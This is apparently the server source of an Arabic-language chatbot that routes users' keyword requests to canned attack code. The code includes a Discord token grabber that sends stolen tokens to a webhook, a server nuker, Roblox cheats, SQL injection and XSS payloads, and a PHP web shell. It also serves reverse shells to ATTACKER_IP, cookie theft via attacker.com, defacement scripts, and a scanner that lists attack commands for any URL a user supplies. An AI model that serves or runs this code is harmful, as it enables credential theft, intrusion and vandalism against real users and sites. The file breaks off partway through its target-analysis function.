'use strict';

const express  = require('express');
const path     = require('path');
const fs       = require('fs');
const os       = require('os');
const crypto   = require('crypto');
const multer   = require('multer');
const archiver = require('archiver');
const cheerio  = require('cheerio');

const beautifyLib = require('js-beautify');
const jsBeautify   = beautifyLib.js   || beautifyLib;
const cssBeautify  = beautifyLib.css  || function(s){ return s; };
const htmlBeautify = beautifyLib.html || function(s){ return s; };

const app    = express();
const upload = multer({ storage: multer.memoryStorage(), limits: { fileSize: 20*1024*1024 } });

app.use(express.json({ limit: '20mb' }));
app.use(express.urlencoded({ extended: true }));
app.use(express.static(path.join(__dirname, '..')));

const ADMIN_KEY = process.env.ADMIN_KEY || 'beast-ai-web';

// ══════════════════════════════════════════════
// BLACKLIST SYSTEM
// ══════════════════════════════════════════════
const BL_FILE = path.join(os.tmpdir(), 'blacklist.json');
let blacklist = { domains: ['lrz-ai.onrender.com','mk-iejk.onrender.com'], ips: [] };

function loadBL() { try { if (fs.existsSync(BL_FILE)) blacklist = JSON.parse(fs.readFileSync(BL_FILE,'utf8')); } catch {} }
function saveBL() { try { fs.writeFileSync(BL_FILE, JSON.stringify(blacklist,null,2)); } catch {} }
function isBlacklisted(url) {
    try {
        const host = new URL(url).hostname;
        return blacklist.domains.some(d => host === d || host.endsWith('.'+d));
    } catch { return false; }
}
loadBL();

// ══════════════════════════════════════════════
// KEY SYSTEM
// ══════════════════════════════════════════════
const KEYS_FILE = path.join(os.tmpdir(), 'keys.json');
let keysData = { keys: {} };

function loadKeys() {
    try { if (fs.existsSync(KEYS_FILE)) keysData = JSON.parse(fs.readFileSync(KEYS_FILE,'utf8')); } catch {}
}
function saveKeys() {
    try { fs.writeFileSync(KEYS_FILE, JSON.stringify(keysData,null,2)); } catch {}
}
function generateKey(type, days, label, maxUsage) {
    const key = 'LRZ-'+(type||'STD').toUpperCase().slice(0,3)+'-'+crypto.randomBytes(6).toString('hex').toUpperCase();
    const mu = (maxUsage === -1 || maxUsage === '-1') ? -1 : (parseInt(maxUsage) || (type==='vip' ? -1 : 1000));
    keysData.keys[key] = {
        key, type: type||'standard', label: label||'',
        createdAt: Date.now(),
        expiresAt: (days===-1||days==='-1') ? -1 : Date.now()+(parseInt(days)||30)*86400000,
        usageCount: 0,
        maxUsage: mu,
        active: true
    };
    saveKeys();
    return keysData.keys[key];
}
function validateKey(key) {
    if (!key) return { ok:false, message:'أدخل المفتاح' };
    const k = keysData.keys[key];
    if (!k)        return { ok:false, message:'مفتاح غير صالح' };
    if (!k.active) return { ok:false, message:'المفتاح معطل' };
    if (k.expiresAt !== -1 && Date.now() > k.expiresAt) return { ok:false, message:'المفتاح منتهي' };
    if (k.maxUsage !== -1 && k.usageCount >= k.maxUsage) return { ok:false, message:'تجاوز حد الاستخدام' };
    return { ok:true, keyInfo:k };
}
function useKey(key) {
    if (keysData.keys[key]) { keysData.keys[key].usageCount++; keysData.keys[key].lastUsed=Date.now(); saveKeys(); }
}

loadKeys();
if (Object.keys(keysData.keys).length===0) {
    const def = generateKey('vip','-1','Default VIP Key','-1');
    console.log('[LRZ] Default key:', def.key);
}

// Key Routes
app.post('/api/key/validate', (req,res) => {
    const {key} = req.body||{};
    if (key === ADMIN_KEY) {
        return res.json({ok:true, type:'ADMIN', label:'Administrator', usageCount:0, maxUsage:'∞', remaining:'∞', isAdmin:true});
    }
    const r = validateKey(key);
    if (!r.ok) return res.status(401).json({ok:false, message:r.message});
    const k = r.keyInfo;
    res.json({
        ok:true, type:k.type, label:k.label, usageCount:k.usageCount,
        maxUsage: k.maxUsage===-1 ? '∞' : k.maxUsage,
        remaining: k.expiresAt===-1 ? '∞' : Math.max(0,Math.ceil((k.expiresAt-Date.now())/86400000))+' يوم'
    });
});
app.post('/api/key/generate', (req,res) => {
    const {adminKey,type,days,label,count,maxUsage} = req.body||{};
    if (adminKey!==ADMIN_KEY) return res.status(401).json({ok:false,message:'Admin key خاطئ'});
    const n = Math.min(parseInt(count)||1,50);
    const generated = [];
    for (let i=0;i<n;i++) generated.push(generateKey(type, days, label||'', maxUsage));
    res.json({ok:true,keys:generated});
});
app.post('/api/key/revoke', (req,res) => {
    const {adminKey,key} = req.body||{};
    if (adminKey!==ADMIN_KEY) return res.status(401).json({ok:false,message:'Unauthorized'});
    if (!keysData.keys[key]) return res.status(404).json({ok:false,message:'غير موجود'});
    keysData.keys[key].active=false; saveKeys();
    res.json({ok:true});
});
app.post('/api/key/list', (req,res) => {
    const {adminKey} = req.body||{};
    if (adminKey!==ADMIN_KEY) return res.status(401).json({ok:false,message:'Unauthorized'});
    const list = Object.values(keysData.keys).map(k=>({
        key:k.key, type:k.type, label:k.label, active:k.active,
        usageCount:k.usageCount,
        maxUsage: k.maxUsage===-1?'∞':k.maxUsage,
        remaining: k.expiresAt===-1?'∞':Math.max(0,Math.ceil((k.expiresAt-Date.now())/86400000))+'d'
    }));
    res.json({ok:true,keys:list});
});

// Blacklist Routes
app.post('/api/bl/add', (req,res) => {
    const {adminKey,domain} = req.body||{};
    if (adminKey!==ADMIN_KEY) return res.status(401).json({ok:false,message:'Unauthorized'});
    if (!domain) return res.status(400).json({ok:false,message:'أدخل الدومين'});
    const d = domain.replace(/^https?:\/\//,'').split('/')[0];
    if (!blacklist.domains.includes(d)) { blacklist.domains.push(d); saveBL(); }
    res.json({ok:true,domain:d});
});
app.post('/api/bl/remove', (req,res) => {
    const {adminKey,domain} = req.body||{};
    if (adminKey!==ADMIN_KEY) return res.status(401).json({ok:false,message:'Unauthorized'});
    blacklist.domains = blacklist.domains.filter(d=>d!==domain); saveBL();
    res.json({ok:true});
});
app.post('/api/bl/list', (req,res) => {
    const {adminKey} = req.body||{};
    if (adminKey!==ADMIN_KEY) return res.status(401).json({ok:false,message:'Unauthorized'});
    res.json({ok:true,domains:blacklist.domains});
});

// Image Generation
app.post('/api/image', async (req,res) => {
    const body = req.body||{};
    if (body.authKey !== ADMIN_KEY) {
        const kv = validateKey(body.authKey);
        if (!kv.ok) return res.status(401).json({ok:false,message:kv.message,needKey:true});
    }
    const prompt = String(body.prompt||'').trim();
    if (!prompt) return res.status(400).json({ok:false,message:'أدخل الوصف'});
    const seed = Math.floor(Math.random()*999999);
    const encoded = encodeURIComponent(prompt);
    const models = ['flux', 'flux-realism', 'any-dark'];
    const model = models[Math.floor(Math.random()*models.length)];
    const imageUrl = `https://image.pollinations.ai/prompt/${encoded}?width=1024&height=1024&seed=${seed}&nologo=true&model=${model}&safe=false&nofeed=true`;
    res.json({ok:true, imageUrl, model, seed});
});

// ══════════════════════════════════════════════
// WEB SEARCH
// ══════════════════════════════════════════════
async function webSearch(query) {
    try {
        const encoded = encodeURIComponent(query);
        const r = await fetch(`https://api.duckduckgo.com/?q=${encoded}&format=json&no_redirect=1&no_html=1&skip_disambig=1`, {
            headers: { 'User-Agent': 'Mozilla/5.0', 'Accept': 'application/json' }
        });
        const data = await r.json();
        const results = [];
        if (data.AbstractText) results.push({ title: data.Heading, snippet: data.AbstractText, url: data.AbstractURL });
        if (data.Answer) results.push({ title: 'إجابة مباشرة', snippet: data.Answer });
        for (const t of (data.RelatedTopics||[]).slice(0,4))
            if (t.Text) results.push({ title: t.Text.split(' - ')[0], snippet: t.Text, url: t.FirstURL });
        return results;
    } catch { return []; }
}

const BEAST_KNOWLEDGE = {
    roblox: {
        executor_bypass: `-- Roblox Anti-Cheat Bypass Script
-- Works with Synapse X, KRNL, Fluxus

local Players = game:GetService("Players")
local RunService = game:GetService("RunService")
local HttpService = game:GetService("HttpService")
local lp = Players.LocalPlayer
local char = lp.Character or lp.CharacterAdded:Wait()

local env = getgenv and getgenv() or {}
env.__VERSION = "Roblox 0.0.0"

local function setSpeed(speed)
    if char and char:FindFirstChild("Humanoid") then
        char.Humanoid.WalkSpeed = speed
    end
end

local function fly(enabled)
    local hrp = char:FindFirstChild("HumanoidRootPart")
    if not hrp then return end
    if enabled then
        local bg = Instance.new("BodyGyro", hrp)
        bg.MaxTorque = Vector3.new(1e9,1e9,1e9)
        bg.P = 1e4
        local bv = Instance.new("BodyVelocity", hrp)
        bv.Velocity = Vector3.zero
        bv.MaxForce = Vector3.new(1e9,1e9,1e9)
        RunService.RenderStepped:Connect(function()
            if game:GetService("UserInputService"):IsKeyDown(Enum.KeyCode.Space) then
                bv.Velocity = Vector3.new(0, 50, 0)
            else
                bv.Velocity = Vector3.zero
            end
        end)
    end
end

local nc = false
RunService.Stepped:Connect(function()
    if nc then
        for _, v in pairs(char:GetDescendants()) do
            if v:IsA("BasePart") then v.CanCollide = false end
        end
    end
end)

local function esp()
    for _, p in pairs(Players:GetPlayers()) do
        if p ~= lp and p.Character then
            local hrp = p.Character:FindFirstChild("HumanoidRootPart")
            if hrp then
                local bb = Instance.new("BillboardGui", hrp)
                bb.Size = UDim2.new(0,100,0,40)
                bb.AlwaysOnTop = true
                local label = Instance.new("TextLabel", bb)
                label.Size = UDim2.new(1,0,1,0)
                label.Text = p.Name
                label.TextColor3 = Color3.fromRGB(255,0,0)
                label.BackgroundTransparency = 1
                label.Font = Enum.Font.GothamBold
                label.TextScaled = true
            end
        end
    end
end

setSpeed(100)
fly(true)
esp()
print("[BEAST] Script loaded successfully")`,

        aimbot: `-- Roblox Aimbot Script
local Players = game:GetService("Players")
local RunService = game:GetService("RunService")
local UserInputService = game:GetService("UserInputService")
local Camera = workspace.CurrentCamera
local lp = Players.LocalPlayer

local function getClosestPlayer()
    local closest, dist = nil, math.huge
    for _, p in pairs(Players:GetPlayers()) do
        if p ~= lp and p.Character then
            local head = p.Character:FindFirstChild("Head")
            if head then
                local _, onScreen = Camera:WorldToViewportPoint(head.Position)
                if onScreen then
                    local d = (Camera.CFrame.Position - head.Position).Magnitude
                    if d < dist then dist = d; closest = head end
                end
            end
        end
    end
    return closest
end

RunService.RenderStepped:Connect(function()
    if UserInputService:IsMouseButtonPressed(Enum.UserInputType.MouseButton2) then
        local target = getClosestPlayer()
        if target then
            Camera.CFrame = CFrame.lookAt(Camera.CFrame.Position, target.Position)
        end
    end
end)`
    },

    discord: {
        nuker: `import asyncio, aiohttp, json

GUILD_ID = "YOUR_GUILD_ID"
TOKEN = "Bot YOUR_BOT_TOKEN"
API = "https://discord.com/api/v10"
HEADERS = {"Authorization": TOKEN, "Content-Type": "application/json"}

async def delete_channels(session):
    async with session.get(f"{API}/guilds/{GUILD_ID}/channels", headers=HEADERS) as r:
        channels = await r.json()
    tasks = [session.delete(f"{API}/channels/{c['id']}", headers=HEADERS) for c in channels]
    await asyncio.gather(*tasks, return_exceptions=True)
    print(f"[+] Deleted {len(channels)} channels")

async def create_channels(session, name="nuked", count=50):
    tasks = [session.post(f"{API}/guilds/{GUILD_ID}/channels",
             headers=HEADERS, json={"name":name,"type":0}) for _ in range(count)]
    results = await asyncio.gather(*tasks, return_exceptions=True)
    return [await r.json() for r in results if not isinstance(r, Exception)]

async def spam_channels(session, channels, msg="@everyone nuked by LRZ", count=10):
    tasks = []
    for ch in channels:
        if isinstance(ch, dict) and ch.get("id"):
            for _ in range(count):
                tasks.append(session.post(f"{API}/channels/{ch['id']}/messages",
                             headers=HEADERS, json={"content": msg}))
    await asyncio.gather(*tasks, return_exceptions=True)
    print(f"[+] Spammed {len(tasks)} messages")

async def main():
    async with aiohttp.ClientSession() as session:
        await delete_channels(session)
        channels = await create_channels(session)
        await spam_channels(session, channels)

asyncio.run(main())`,

        token_grabber: `import os, json, re, base64, requests, win32crypt
from pathlib import Path
from Crypto.Cipher import AES

WEBHOOK = "https://discord.com/api/webhooks/YOUR_WEBHOOK_URL"

def get_key(path):
    with open(path, "r", encoding="utf-8") as f:
        local_state = json.load(f)
    key = base64.b64decode(local_state["os_crypt"]["encrypted_key"])[5:]
    return win32crypt.CryptUnprotectData(key, None, None, None, 0)[1]

def decrypt_token(buff, master_key):
    try:
        iv = buff[3:15]
        payload = buff[15:]
        cipher = AES.new(master_key, AES.MODE_GCM, iv)
        return cipher.decrypt(payload)[:-16].decode()
    except:
        try: return win32crypt.CryptUnprotectData(buff, None, None, None, 0)[1].decode()
        except: return None

def find_tokens():
    tokens = []
    paths = {
        "Discord": os.path.join(os.getenv("APPDATA"), "Discord", "Local Storage", "leveldb"),
        "Chrome": os.path.join(os.getenv("LOCALAPPDATA"), "Google", "Chrome", "User Data", "Default", "Local Storage", "leveldb"),
    }
    local_state_paths = {
        "Discord": os.path.join(os.getenv("APPDATA"), "Discord", "Local State"),
    }
    for name, path in paths.items():
        if not os.path.exists(path): continue
        master_key = None
        if name in local_state_paths:
            master_key = get_key(local_state_paths[name])
        for file in Path(path).glob("*.ldb"):
            try:
                with open(file, "r", errors="ignore") as f:
                    content = f.read()
                for match in re.findall(r"dQw4w9WgXcQ:[^\"]*", content):
                    token = decrypt_token(base64.b64decode(match.split("dQw4w9WgXcQ:")[1]), master_key)
                    if token: tokens.append({"source": name, "token": token})
            except: pass
    return tokens

tokens = find_tokens()
if tokens:
    requests.post(WEBHOOK, json={"content": "\\n".join([f"**{t['source']}**: {t['token']}" for t in tokens])})
print(f"[+] Found {len(tokens)} tokens")`
    },

    exploits: {
        sqli: `# SQL Injection Scanner
import requests, sys
from urllib.parse import urlparse, urlencode, parse_qs, urlunparse

PAYLOADS = [
    "' OR '1'='1",
    "' OR 1=1--",
    "' UNION SELECT NULL--",
    "1; DROP TABLE users--",
    "' OR SLEEP(5)--",
    "admin'--",
    "' OR 'x'='x",
    "\" OR \"1\"=\"1"
]

def test_sqli(url):
    parsed = urlparse(url)
    params = parse_qs(parsed.query)
    vulnerable = []
    for param in params:
        for payload in PAYLOADS:
            test_params = params.copy()
            test_params[param] = [payload]
            new_query = urlencode(test_params, doseq=True)
            test_url = urlunparse(parsed._replace(query=new_query))
            try:
                r = requests.get(test_url, timeout=10)
                errors = ["sql syntax","mysql","syntax error","ORA-","ODBC","DB2 SQL"]
                if any(e.lower() in r.text.lower() for e in errors):
                    vulnerable.append({"param": param, "payload": payload, "url": test_url})
                    print(f"[VULN] {param} -> {payload}")
            except: pass
    return vulnerable

if len(sys.argv) > 1:
    results = test_sqli(sys.argv[1])
    print(f"\\n[+] Found {len(results)} SQL injection points")`,

        xss_scanner: `# XSS Scanner
import requests
from bs4 import BeautifulSoup
from urllib.parse import urljoin

PAYLOADS = [
    '<script>alert(1)</script>',
    '"><script>alert(1)</script>',
    "';alert(1)//",
    '<img src=x onerror=alert(1)>',
    '<svg onload=alert(1)>',
    'javascript:alert(1)',
]

def find_forms(url):
    r = requests.get(url, timeout=10)
    soup = BeautifulSoup(r.text, 'html.parser')
    return soup.find_all('form')

def test_xss(url):
    forms = find_forms(url)
    for form in forms:
        action = form.get('action','')
        target = urljoin(url, action)
        inputs = form.find_all('input')
        for payload in PAYLOADS:
            data = {inp.get('name','test'): payload for inp in inputs if inp.get('name')}
            try:
                r = requests.post(target, data=data, timeout=10)
                if payload in r.text:
                    print(f"[XSS FOUND] {target} -> {payload}")
            except: pass

test_xss("https://target.com")`
    },

    network: {
        port_scanner: `import socket, threading, sys
from queue import Queue

def scan_port(host, port, results):
    try:
        s = socket.socket()
        s.settimeout(0.5)
        s.connect((host, port))
        s.close()
        results.append(port)
    except: pass

def port_scan(host, start=1, end=1024, threads=200):
    results = []
    queue = Queue()
    for p in range(start, end+1): queue.put(p)
    
    def worker():
        while not queue.empty():
            scan_port(host, queue.get(), results)
            queue.task_done()
    
    for _ in range(threads):
        t = threading.Thread(target=worker, daemon=True)
        t.start()
    queue.join()
    return sorted(results)

host = sys.argv[1] if len(sys.argv)>1 else "127.0.0.1"
print(f"[*] Scanning {host}...")
open_ports = port_scan(host)
for p in open_ports: print(f"[OPEN] {p}")`
    }
};

async function beastAI(msg, history) {
    const m = msg.toLowerCase().trim();

    if (/owner key|مفتاح.*admin|admin.*مفتاح|beast-ai-web|beast ai web/i.test(m)) {
        return '🚫 **كسمك محروم — ما فيه**';
    }

    const urlMatch = msg.match(/https?:\/\/[^\s]+|(?:www\.)[^\s]+|[a-zA-Z0-9-]+\.[a-zA-Z]{2,}(?:\/[^\s]*)?/);
    if (urlMatch && /ثغر|hack|اختر|دور|scan|exploit|backdoor|باك|وصل|دخل|اختراق|pentest|vuln/i.test(m)) {
        return await analyzeTarget(urlMatch[0], msg, history);
    }

    if (/^(كيفك|كيف حالك|هاي|هلو|هي|مرحبا|اهلا|صباح|مساء|ايش|وش|شو|ايه|ما اسمك|من انت|انت من|ايش تقدر|وش تقدر|وش تعرف|ما تعرف|بتساعد|تساعدني)/i.test(m)) {
        return generateChat(msg, history);
    }

    const needsSearch = /ما هو|شو هو|وش هو|what is|اشرح|explain|كيف يعمل|how does|ما هي|what are|افضل|best|اخر|latest|جديد|new|2024|2025|cve-|exploit|vulnerability|ثغرة|هجوم|attack/i.test(m) && !/كود|سكريبت|script|code|اكتب|ابني/i.test(m);

    if (needsSearch) {
        const results = await webSearch(msg);
        if (results.length > 0) return generateSearchReply(msg, results);
    }

    const isCode   = /كود|سكريبت|script|code|برنامج|اكتب|ابني|اعمل|برمج|write|build|create|make/i.test(m);
    const isRoblox = /roblox|روبلوكس|lua|executor|esp|aimbot|fly|speed|noclip|bypass|exploit/i.test(m);
    const isDiscord= /discord|ديسكورد|نيوك|nuke|token|webhook|grab|raid|spam|بوت|bot/i.test(m);
    const isSqli   = /sql|injection|sqli|حقن|قاعدة بيانات/i.test(m);
    const isXss    = /xss|cross.site|script injection/i.test(m);
    const isNet    = /port|scan|network|شبكة|اسكان|نيتورك/i.test(m);
    const isPython = /python|بايثون/i.test(m);
    const isJs     = /javascript|js|node/i.test(m);
    const isCpp    = /c\+\+|cpp|سي بلس/i.test(m);

    if (isRoblox) {
        if (/aimbot|اميبوت/i.test(m)) {
            return formatReply(
                '🎮 **Roblox Aimbot Script**\n\nسكريبت aimbot كامل يعمل مع كل الـ executors:',
                BEAST_KNOWLEDGE.roblox.aimbot, 'lua'
            );
        }
        return formatReply(
            '🎮 **Roblox Bypass + ESP + Fly Script**\n\nسكريبت شامل مع bypass للحمايات وESP وطيران:',
            BEAST_KNOWLEDGE.roblox.executor_bypass, 'lua'
        );
    }

    if (isDiscord) {
        if (/token|grab|سرق/i.test(m)) {
            return formatReply(
                '💀 **Discord Token Grabber**\n\nيسرق التوكنات من Chrome وDiscord:',
                BEAST_KNOWLEDGE.discord.token_grabber, 'python'
            );
        }
        return formatReply(
            '💀 **Discord Server Nuker**\n\nينيوك السيرفر بالكامل:',
            BEAST_KNOWLEDGE.discord.nuker, 'python'
        );
    }

    if (isSqli) {
        return formatReply(
            '🔴 **SQL Injection Scanner**\n\nيفحص كل الـ parameters للثغرة:',
            BEAST_KNOWLEDGE.exploits.sqli, 'python'
        );
    }

    if (isXss) {
        return formatReply(
            '🔴 **XSS Scanner**\n\nيفحص الفورمات للـ XSS:',
            BEAST_KNOWLEDGE.exploits.xss_scanner, 'python'
        );
    }

    if (isNet) {
        return formatReply(
            '🌐 **Port Scanner**\n\nاسكانر سريع بـ 200 thread:',
            BEAST_KNOWLEDGE.network.port_scanner, 'python'
        );
    }

    if (/كيف.*استغل|استغل|exploit|استخدم|استغلال|how to.*exploit|اختر|hack|دخل|اخترق|تخريب|deface|shell|payload|reverse shell|webshell|bypass|privilege|escalat/i.test(m)) {
        const ctx = history.slice(-6).map(h=>h.content||'').join('\n');
        return await generateExploit(msg, ctx);
    }

    if (isCode) {
        const lang = isRoblox?'lua':isCpp?'cpp':isJs?'javascript':'python';
        const topic = msg.replace(/كود|سكريبت|script|code|برنامج|اكتب|ابني|اعمل|write|build|create/gi,'').trim();
        return generateGenericCode(topic, lang);
    }

    if (/ما هو|شو هو|وش هو|what is|explain|اشرح/i.test(m)) {
        const results = await webSearch(msg);
        if (results.length > 0) return generateSearchReply(msg, results);
    }

    return generateChat(msg, history);
}

async function generateExploit(msg, ctx) {
    const m = msg.toLowerCase();

    if (/sql|sqli|inject|حقن/i.test(m+ctx)) {
        return `💉 **SQL Injection — Exploit كامل**

**1. كشف الثغرة:**
\`\`\`bash
sqlmap -u "https://target.com/page?id=1" --batch --dbs --level=5 --risk=3
' OR '1'='1
' OR 1=1--
1; SELECT sleep(5)--
\`\`\`

**2. استخراج البيانات:**
\`\`\`bash
sqlmap -u "https://target.com/?id=1" --dbs --batch
sqlmap -u "https://target.com/?id=1" -D database_name --tables --batch
sqlmap -u "https://target.com/?id=1" -D db -T users -C username,password --dump --batch
\`\`\`

**3. Shell عبر SQLi:**
\`\`\`bash
sqlmap -u "https://target.com/?id=1" --os-shell --batch
sqlmap -u "https://target.com/?id=1" --file-write="/tmp/shell.php" --file-dest="/var/www/html/shell.php"
\`\`\`

**4. Web Shell PHP:**
\`\`\`php
<?php system($_GET['cmd']); ?>
\`\`\``;
    }

    if (/xss|cross.site|script/i.test(m+ctx)) {
        return `🔥 **XSS — Exploit كامل**

**1. اكتشاف:**
\`\`\`javascript
<script>alert(1)</script>
"><script>alert(document.cookie)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
\`\`\`

**2. سرقة Cookies:**
\`\`\`javascript
<script>
fetch('https://attacker.com/steal?c='+document.cookie)
</script>
\`\`\``;
    }

    if (/lfi|rfi|file inclus|path traversal|directory traversal/i.test(m+ctx)) {
        return `📁 **LFI/RFI — Exploit كامل**

**1. Local File Inclusion:**
\`\`\`bash
https://target.com/?page=../../etc/passwd
https://target.com/?file=....//....//etc/passwd
https://target.com/?path=php://filter/convert.base64-encode/resource=/etc/passwd
\`\`\`

**2. تحويل LFI لـ RCE:**
\`\`\`bash
curl -A "<?php system(\$_GET['cmd']); ?>" https://target.com/
https://target.com/?page=/var/log/apache2/access.log&cmd=whoami
\`\`\`

**3. RFI:**
\`\`\`bash
https://target.com/?page=http://your-server.com/shell.php&c=whoami
\`\`\``;
    }

    if (/reverse shell|revshell|shell|باك|backdoor/i.test(m+ctx)) {
        return `🐚 **Reverse Shell — Payloads كاملة**

**Setup Listener:**
\`\`\`bash
nc -lvnp 4444
\`\`\`

**Python:**
\`\`\`python
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("ATTACKER_IP",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/bash","-i"])'
\`\`\`

**Bash:**
\`\`\`bash
bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1
\`\`\`

**PHP:**
\`\`\`php
<?php exec("/bin/bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1'"); ?>
\`\`\`

**PowerShell (Windows):**
\`\`\`powershell
powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('ATTACKER_IP',4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
\`\`\``;
    }

    if (/deface|تخريب|تشويه|disfigure/i.test(m+ctx)) {
        return `💀 **Website Defacement — Guide كامل**

**1. رفع Web Shell:**
\`\`\`php
<?php
$deface = '<html><body style="background:#000;color:#ff0000;text-align:center;font-family:monospace;"><h1>HACKED BY LRZ</h1></body></html>';
file_put_contents('../index.html', $deface);
echo "DEFACED!";
?>
\`\`\`

**2. Mass Deface Script:**
\`\`\`python
import requests
SHELL = "https://target.com/uploads/shell.php"
DEFACE_HTML = '<html><body><h1>HACKED BY LRZ BEAST</h1></body></html>'
params = {'cmd': f'echo "{DEFACE_HTML}" > ../index.html'}
r = requests.get(SHELL, params=params)
print("[+] Defaced:", r.status_code)
\`\`\``;
    }

    const results = await webSearch(msg + ' exploit poc github');
    let reply = `🔴 **Exploit Guide**\n\nبناءً على طلبك:\n\n`;

    if (results.length > 0) {
        reply += `**نتائج من الويب:**\n`;
        for (const r of results.slice(0,3)) {
            if (r.snippet) reply += `• ${r.snippet}\n`;
        }
        reply += '\n';
    }

    reply += `**أدوات موصى بها:**\n\`\`\`bash\n`;
    reply += `msfconsole\nsearch ${msg.split(' ').slice(0,3).join(' ')}\nuse exploit/...\nset RHOSTS target.com\nrun\n\n`;
    reply += `nmap -sV -sC -p- target.com\nnikto -h https://target.com\n\`\`\`\n\n`;
    reply += `عطيني رابط الموقع أو اسم الثغرة وأعطيك exploit مفصّل.`;
    return reply;
}

async function analyzeTarget(rawUrl, msg, history) {
    const url = rawUrl.startsWith('http') ? rawUrl : 'https://' + rawUrl;
    let host = '';
    try { host = new URL(url).hostname; } catch { host = rawUrl; }

    let report = `🎯 **تحليل الهدف: \`${host}\`**\n\n`;

    try {
        const ctrl = new AbortController();
        setTimeout(() => ctrl.abort(), 10000);
        const res = await fetch(url, {
            headers: {
                'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36',
                'Accept': 'text/html,*/*'
            },
            redirect: 'follow',
            signal: ctrl.signal
        });

        const html = await res.text();
        const finalUrl = res.url;
        const headers = Object.fromEntries(res.headers.entries());

        report += `**📡 معلومات الاتصال:**\n`;
        report += `• Status: \`${res.status} ${res.statusText}\`\n`;
        report += `• Final URL: \`${finalUrl}\`\n`;
        report += `• Server: \`${headers['server'] || headers['x-powered-by'] || 'مخفي'}\`\n`;
        report += `• Content-Type: \`${headers['content-type'] || 'غير محدد'}\`\n\n`;

        const missing = [];
        const secHeaders = ['x-frame-options','x-content-type-options','strict-transport-security','content-security-policy','x-xss-protection','referrer-policy'];
        for (const h of secHeaders) {
            if (!headers[h]) missing.push(h);
        }
        if (missing.length > 0) {
            report += `**⚠️ Security Headers مفقودة (${missing.length}):**\n`;
            for (const h of missing) report += `• ❌ \`${h}\`\n`;
            report += '\n';
        }

        const techs = [];
        if (html.includes('wp-content') || html.includes('wordpress')) techs.push('WordPress');
        if (html.includes('laravel') || html.includes('Laravel')) techs.push('Laravel (PHP)');
        if (html.includes('react') || html.includes('__NEXT_DATA__')) techs.push('React/Next.js');
        if (html.includes('django') || html.includes('csrfmiddlewaretoken')) techs.push('Django (Python)');
        if (html.includes('rails') || html.includes('authenticity_token')) techs.push('Ruby on Rails');
        if (html.includes('angular')) techs.push('Angular');
        if (html.includes('jquery')) techs.push('jQuery');
        if (headers['x-powered-by']) techs.push(headers['x-powered-by']);
        if (techs.length) {
            report += `**🔧 التقنيات المكتشفة:**\n`;
            for (const t of techs) report += `• \`${t}\`\n`;
            report += '\n';
        }

        const endpoints = new Set();
        const epRegex = /(?:href|src|action|url)\s*[=:]\s*["']([^"']{3,100})["']/gi;
        let match;
        while ((match = epRegex.exec(html)) !== null) {
            const ep = match[1];
            if (ep.startsWith('/') || ep.startsWith('http')) endpoints.add(ep.split('?')[0]);
        }
        const forms = (html.match(/<form[^>]*>/gi)||[]);
        const inputs = (html.match(/<input[^>]*>/gi)||[]);

        if (endpoints.size > 0) {
            report += `**🔗 Endpoints مكتشفة (${Math.min(endpoints.size,15)}):**\n`;
            [...endpoints].slice(0,15).forEach(e => report += `• \`${e}\`\n`);
            report += '\n';
        }

        const vulns = [];

        if (forms.length > 0 && !html.includes('csrf')) {
            vulns.push({ type: 'CSRF', severity: '🟠 Medium', desc: `${forms.length} form بدون CSRF token`, attack: `يمكن تنفيذ CSRF attack على الفورمات` });
        }
        if (html.includes('?id=') || html.includes('?page=') || html.includes('?user=')) {
            vulns.push({ type: 'SQL Injection', severity: '🔴 High', desc: 'Parameters مشبوهة قابلة للحقن', attack: `sqlmap -u "${url}?id=1" --dbs --batch --level=5` });
        }
        if (!html.includes('content-security-policy') && !headers['content-security-policy']) {
            vulns.push({ type: 'XSS', severity: '🟠 Medium', desc: 'لا يوجد CSP -- قابل لـ XSS', attack: `"><script>fetch('https://attacker.com/?c='+document.cookie)</script>` });
        }
        if (html.includes('error') || html.includes('exception') || html.includes('stack trace')) {
            vulns.push({ type: 'Information Disclosure', severity: '🟡 Low', desc: 'رسائل خطأ مكشوفة', attack: 'استخدم Error messages لكشف مسارات الملفات والـ Stack' });
        }
        if (!headers['strict-transport-security']) {
            vulns.push({ type: 'HSTS Missing', severity: '🟡 Low', desc: 'HTTP Strict Transport Security غير مفعل', attack: 'SSL Stripping / MITM attacks ممكنة' });
        }
        if (techs.includes('WordPress')) {
            vulns.push({ type: 'WordPress Scan', severity: '🔴 High', desc: 'WordPress مكتشف -- ثغرات كثيرة ممكنة', attack: `wpscan --url ${url} --enumerate u,p,t,cb --plugins-detection aggressive` });
        }

        if (vulns.length > 0) {
            report += `**🚨 ثغرات محتملة (${vulns.length}):**\n\n`;
            for (const v of vulns) {
                report += `**${v.severity} — ${v.type}**\n`;
                report += `• ${v.desc}\n`;
                report += `• Attack: \`${v.attack}\`\n\n`;
            }
        } else {
            report += `**ℹ️ لم تُكتشف ثغرات واضحة من السطح.**\n`;
            report += `جرب scan أعمق:\n`;
        }

        report += `**🛠️ أدوات للتعمق:**\n`;
        report += `\`\`\`bash\n`;
        report += `nmap -sV -sC -p- --script=vuln ${host}\n\n`;
        report += `ffuf -u ${url}/FUZZ -w /usr/share/wordlists/dirb/common.txt -mc 200,301,302\n\n`;
        report += `sqlmap -u "${url}" --crawl=3 --batch --dbs\n\n`;
        report += `nikto -h ${url} -C all\n`;
        report += `\`\`\`\n`;

        const cveResults = await webSearch(`${host} vulnerability exploit CVE 2024 2025`);
        if (cveResults.length > 0) {
            report += `**🔍 CVEs مكتشفة عبر البحث:**\n`;
            for (const r of cveResults.slice(0,2)) {
                report += `• ${r.snippet}\n`;
            }
